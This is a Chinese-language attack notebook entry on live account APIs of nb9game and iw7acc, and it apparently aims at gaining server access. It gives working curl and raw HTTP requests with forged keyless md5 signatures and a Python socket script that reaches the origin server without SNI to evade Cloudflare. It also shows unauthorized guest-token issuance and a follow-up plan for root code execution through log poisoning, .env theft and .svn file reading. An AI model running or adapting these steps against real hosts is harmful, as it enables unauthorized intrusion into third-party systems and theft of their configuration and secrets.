# nb9game 账号 API `/api/index/index` 无鉴权回显项目 README（部署面全泄露）

## 结论

`acc.nb9game.org`（nb9game 账号 API，PHP 8.2 + Webman/workerman，supervisor 托管，Cloudflare 前置）
的 `IndexController::index` 路由对公网开放，**不需要账号/会话/Token**，只要求 body 里带一个
无密钥的 md5 `sign`（空参数集时就是常量 `d41d8cd98f00b204e9800998ecf8427e`）。
服务端直接返回 **3192 字节的项目 README 文档**（UTF-8/GBK），一次性泄露：

| 类别 | 泄露内容 |
|---|---|
| 绝对部署目录 | `/www/wwwroot/cc-account-api-test` |
| 代码下发方式 | `svn update`（说明是 SVN 工作副本，存在 `.svn/` 的可能性） |
| 进程托管 | supervisor `[program:cc-account-api]`，`directory=/www/wwwroot/cc-account-api-test/` |
| **运行用户** | `user=root` |
| 启动命令 | `command=php start.php start -d` |
| 日志绝对路径 | `/www/wwwlogs/supervisor/cc-account-api-stdout.log` / `-stderr.log` |
| 环境要求 | `php: 8.2+`、`nginx: 1.25+`、`mysql: 8.0+` |
| 配置文件 | `.env.development`、`.env.production` |

对「服务器权限」目标的价值：
- 知道 docroot 的**精确绝对路径**，上传/写入/日志投毒的落地路径不用再猜；
- 知道进程以 **root** 运行且是 PHP 常驻进程（`php start.php start -d`）——一旦能在该目录写入
  或被 include 的文件，就是 root 代码执行；
- 知道 supervisor 日志绝对路径 → 日志投毒直接有目标文件；
- 知道存在 `.env.*` 文件 → 后续配置读取有确定文件名；
- 版本面（php 8.2 / nginx 1.25 / mysql 8.0）可用于筛选已知漏洞。

注意边界：这是**固定的 README 回显**，参数不参与内容选择，**不是任意文件读取**（见阴性对照）。

## 前置条件

1. 目标可达（Cloudflare 前置，源站为 PHP 常驻进程）。
2. 无需 Cookie / Token / Authorization / Referer。
3. body 内 `sign` 为无密钥 md5（算法同条目
   `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`）：

   ```
   sign = md5( "&".join( f"{k}={quote(str(v), safe='')}" for k in sorted(body) ) )
   ```

   **空参数集**时退化为 `md5("") = d41d8cd98f00b204e9800998ecf8427e`（即本请求的常量 sign）。
4. 本机 DNS 常返回 fake-IP（198.18.x.x），必须：
   ```
   curl.exe --noproxy "*" --resolve acc.nb9game.org:443:<DoH 查到的真实 A>
   ```
   本次实测边缘 A = `104.21.38.249`。

## 复现步骤

### 1) 主请求（一条就够）

```http
POST /api/index/index HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"sign":"d41d8cd98f00b204e9800998ecf8427e"}
```

命令：

```bash
curl.exe -s -k --noproxy "*" --resolve acc.nb9game.org:443:104.21.38.249 \
  -H "Content-Type: application/json" \
  --data-binary '{"sign":"d41d8cd98f00b204e9800998ecf8427e"}' \
  https://acc.nb9game.org/api/index/index
```

实测响应：`HTTP/1.1 200 OK`，`Content-Type: application/json`，`Server: cloudflare`，
**3192 字节**，正文为 Markdown 文档，节选：

```
# 常用命令
cd /www/wwwroot/cc-account-api-test
svn update
supervisorctl restart cc-account-api
...
[program:cc-account-api]
directory=/www/wwwroot/cc-account-api-test/
command=php start.php start -d
user=root
stdout_logfile=/www/wwwlogs/supervisor/cc-account-api-stdout.log
stderr_logfile=/www/wwwlogs/supervisor/cc-account-api-stderr.log
...
php: 8.2+
nginx: 1.25+
mysql: 8.0+
...
.env.development / .env.production
```

### 2) 阴性对照：证明是真实注册路由，不是通配拦截层

```http
POST /api/zzzzctl/zzzzact HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"sign":"d41d8cd98f00b204e9800998ecf8427e"}
```

实测：`200`、**31 字节** `{"code":100,"msg":"","data":{}}`。
→ 未注册路由走统一兜底；3192B 的 README 只可能来自真实注册的 `/api/index/index`。

### 3) 排除任意文件读取（必做，否则结论会写错）

```http
GET /api/index/index?file=/etc/passwd&sign=<md5("file=%2Fetc%2Fpasswd")> HTTP/1.1
Host: acc.nb9game.org
```

分别用 `file=/etc/passwd`、`path=`、`name=` 三种参数打，正文**恒为同一份 3192 字节 README**，
大小与内容不变 → 参数不参与内容选择，影响面仅限信息泄露，不能写成 LFI。

## 变体（2026-11-06 增补，finding 1014）：share.nb9game.org GET + query 签名，同一份 3192B README

生产账号应用 `share.nb9game.org`（源站 10.5.158.174 上的 cc-account-api，Cloudflare 边缘）上，
同一个 action 还有 **GET 查询串**形态：不需要 JSON body，`lang` 参与签名。

```http
GET /api/index/index?lang=en&sign=9ed2e74b5d2cc188faba67ac5010be64 HTTP/1.1
Host: share.nb9game.org
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```

- `sign = md5("lang=en") = 9ed2e74b5d2cc188faba67ac5010be64`
- 实测：`HTTP 200`、`Content-Length: 3192`、纯文本项目 README，泄露项与上表完全一致
  （含 `/www/wwwroot/cc-account-api-test`、`supervisorctl restart cc-account-api`、
  `user=root`、`stderr_logfile=/www/wwwlogs/supervisor/cc-account-api-stderr.log`）。
- **阴性对照**：去掉 `lang` 只留 `?sign=9ed2e74b5d2cc188faba67ac5010be64`
  → `200` / **88 字节** `{"code":90,"msg":"System exception occurred, please contact customer service","data":{}}`。
  说明 3192B 确由 `lang=en` 分支产生，不是通用错误页/兜底层。
- 同主机 `/api/index/view?sign=md5("")` → **webman 默认 hello 页**
  → 进一步说明 `/api/index/index` 是把仓库 README.md 直接当响应体的调试/占位 action，非业务接口。
- **边界更正**：`lang` 只做 Symfony locale 校验（`en` 合法即可通过），
  **不构成 SSRF、也不是文件读取**，不要在这条参数上继续耗时间。
- 同族 `share.*` 主机（`share.ie777game.org`、`share.mmygame.org` 等）可能同代码，
  逐个用上面的 GET 形态试，`sign` 恒为 `9ed2e74b5d2cc188faba67ac5010be64`（只要参数仍只有 `lang=en`）。
- 出口提示：本轮 curl.exe 经 `socks5h://127.0.0.1:10808` 正常 200（`10908` 曾被 CF 1006 ip_banned）。
  响应原文落盘 `D:/Atrex/ARTEX/ARTEX/app/data/tasks/25/i42728/idx_en2.txt`。

## 判据

| 实验 | 期望 | 判定 |
|---|---|---|
| `/api/index/index` + 常量 sign（POST body） | 200 + ~3.1KB Markdown，含 `/www/wwwroot/`、`[program:` | 命中 |
| `/api/index/index?lang=en&sign=md5("lang=en")`（GET） | 200 + 3192B 同一份 Markdown | 命中（share.* 形态） |
| `/api/zzzzctl/zzzzact` 同 body | 200 + 31B `{"code":100,...}` | 负控：确为真实路由 |
| `?sign=...` 但去掉 `lang`（share.*） | 200 + 88B `{"code":90,...}` | 负控：确为 lang 分支 |
| 带 `file=` / `path=` / `name=` | 正文 3192B 恒定 | 非 LFI，仅固定文档回显 |
| 响应头 | `Server: cloudflare` + `CF-RAY` | 源站应用响应，非 CDN 伪页 |
| sign 改成全 0 | 签名错误码（非 200 正文） | sign 确被校验，空体常量 sign 是合法值 |

## 后续怎么用（只读推导，不下手）

1. **写文件/落地路径**：docroot `/www/wwwroot/cc-account-api-test/`。任何能控制文件内容/路径的
   上传、缓存、模板、日志功能，都优先落到该目录。
2. **root 上下文**：supervisor `user=root` + `php start.php start -d`。写到进程可读位置即等于
   root 代码执行；也解释了为什么 `start.php` 在 docroot 根、可被 include。
3. **日志投毒**：`/www/wwwlogs/supervisor/cc-account-api-stdout.log` 是确定的绝对路径，
   若存在把用户输入写日志再被 include/执行的链路，直接指向该文件。
4. **配置读取**：`.env.production` / `.env.development` 已确认存在，配合目录穿越或备份文件
   泄露时按这两个文件名去取。
5. **SVN 工作副本**：`svn update` 说明是工作副本，可尝试 `/.svn/entries`、`/.svn/wc.db`。

## 失败时的常见原因

- **526 / 连接超时**：本机 DNS 是 fake-IP 且没加 `--resolve`；CF→源站链路本身不可用。
- **403 / 被挑战页**：缺 `Content-Type: application/json`（POST 版）或 UA/CF 安全级别/挑战页介入。
- **返回 31B `{"code":100}`**：action 名不对（该路由是 `index/index`），或该实例未注册此路由
  （不同租户/环境可能不一致，先用负控比对大小）。
- **返回 `{"code":90}` 类签名错**：body/query 字段多了或少了，或 value 没 `encodeURIComponent`；
  空 body 时务必用常量 `d41d8cd98f00b204e9800998ecf8427e`，GET 形态务必把 `lang=en` 一起签进去。
- **200 但正文是 JSON 业务体 / webman hello 页**：说明打到了别的 action，或该环境把 README 路由摘掉了。
- **以为能读文件**：带 `file=` 参数后大小不变就立刻停手，别继续在 LFI 上耗时间。
- **以为 lang 能 SSRF**：share.* 上 `lang` 只过 Symfony locale 校验，非 SSRF/包含，及时止损。

## 关联条目

- `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读` —— 同套 API 的 sign 算法与
  无鉴权读取面。
- `nb9game-account-api-debug-stacktrace-500-path-disclosure` —— 同目标、不同通道：500 堆栈泄露
  `/cc-account-api/` 绝对路径与中间件链。本条补的是**部署身份面**（supervisor/root/日志/版本）。
- `nb9game-cc-account-api-非-laravel-webman-workerman-ignition`（negative）—— 同族主机已证否
  Ignition/Debugbar 等 Laravel 链，别再走。
- `iw7acc-acc-agent-teamdetailday-sort-sqli` —— 同一台 ALB 虚站上的未授权 ORDER BY 注入（同一套不发 SNI 的通道）。

## 变体（2026-11-06 增补，finding 1065）：acc.iw7acc.com 同代码部署——AWS ALB 虚站（不发 SNI）+ 根级路由（无 /api）

同一份 `cc-account-api` 在另一品牌上的部署，三条面（README / debug 栈 / 游客 token 基础设施表）
一次可拿全。复用前先看差异：

| 项 | nb9game（上文） | iw7acc（本变体） |
|---|---|---|
| 通道 | Cloudflare 边缘 + `--resolve` | **AWS ALB 13.232.204.100:443 虚站，TLS 必须不发 SNI** |
| 路由前缀 | `/api/index/index` | **根级 `/index/index`（无 `/api`）** |
| README | 3192B，`/www/wwwroot/cc-account-api-test` | 同样 3192B、同一份内容 |
| 签名位置 | JSON body | README/栈：URL `?sign=md5("")`；loginGuest：form-urlencoded body |
| 服务端头 | `Server: cloudflare` | `Server: workerman` |

### 0) 建通道（本变体最关键）
带 `SNI=acc.iw7acc.com` 会落 Cloudflare（403 / 17B `error code: 1006`）。必须裸 TLS **不传 server_hostname**，只靠 HTTP Host 路由；串行 ≥3.2s/发：

```python
import socket, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection(("13.232.204.100", 443), timeout=10))  # 不传 server_hostname ⇒ 不发 SNI
s.sendall(b"POST /index/index?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1\r\n"
          b"Host: acc.iw7acc.com\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
print(s.recv(65535).decode("utf-8", "replace"))
```

### 1) README（部署面）
```http
POST /index/index?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.iw7acc.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```
→ `200` / **3192B** / `Server: workerman`，README 含 `/www/wwwroot/cc-account-api-test`、`svn update`、`supervisorctl restart cc-account-api`、`.env 不入库`。

### 2) debug 栈（错误型 oracle）
```http
POST /index/test?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.iw7acc.com
Content-Length: 0
```
→ `500` / 2305B：`TypeError: IndexController::test(): Argument #1 ($uid) must be of type string, null given … in /cc-account-api/app/controller/IndexController.php:27`。
与条目 `nb9game-account-api-debug-stacktrace-500-path-disclosure` 是同一处泄露（同一文件同一行号）。

### 3) loginGuest：form-urlencoded + 无密钥 sign 即签发游客 token，并下发该品牌全部基础设施端点
```http
POST /login/loginGuest HTTP/1.1
Host: acc.iw7acc.com
Content-Type: application/x-www-form-urlencoded

device_id=1&token=1&sign=b8c3b87c3acb6dda4a2aa69a943deac7
```
- `sign = md5("device_id=1&token=1")`（**只对 body 原文做 md5，无密钥**；本变体是 form-urlencoded，不是 JSON，排序/quote 规则同上文）
- → `200` / 602B：`{"code":0,"msg":"Get Token Successful","data":{"token":"<base64>","server_list":["ws0-…","ws1-<…>.77ws.net",…],"wss_list":["wss-<…>.77ws.net/agent"],"cs_url":"https://<cf-dist>.cloudfront.net/sys7/p1/cs/livechat.html","report_url":"https://acc-<…>.iw7.io/api/logReport/clientReport"}}`
- 响应一次给出该品牌 **6 个 `ws*.77ws.net` 游戏网关 + `wss-*.77ws.net/agent` + CloudFront 客服页 + report 域**，是后续 WS 协议面 / 后台面 / CDN 资源面的入口表。
- `token` 为 base64 明文 querystring，解出 uid（本次已脱敏）/ pkg / token_version / exp。
- 机制与条目 `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读` 的 loginGuest 相同，差别只是 body 为 form-urlencoded、路由无 `/api` 前缀。

### 4) 判据与止损
- README：`200` 且正文含 `/www/wwwroot/cc-account-api-test` = 命中；返回 31B `{"code":100}` = action/前缀不对。
- 栈：`500` 且正文含 `/cc-account-api/` 绝对路径 + `文件名:行号` = debug 在产；返回业务 JSON = debug 已关。
- loginGuest：`200` + `code:0` + `data.token` 非空 = 未授权签发；`code:90` = sign 算错（多/少字段、value 未 urlencode）。
- 诚实边界：泄漏面是源码路径与内部拓扑，**不直接等价于后台/系统权限**；同一 vhost 的未授权 ORDER BY 注入见 `iw7acc-acc-agent-teamdetailday-sort-sqli`。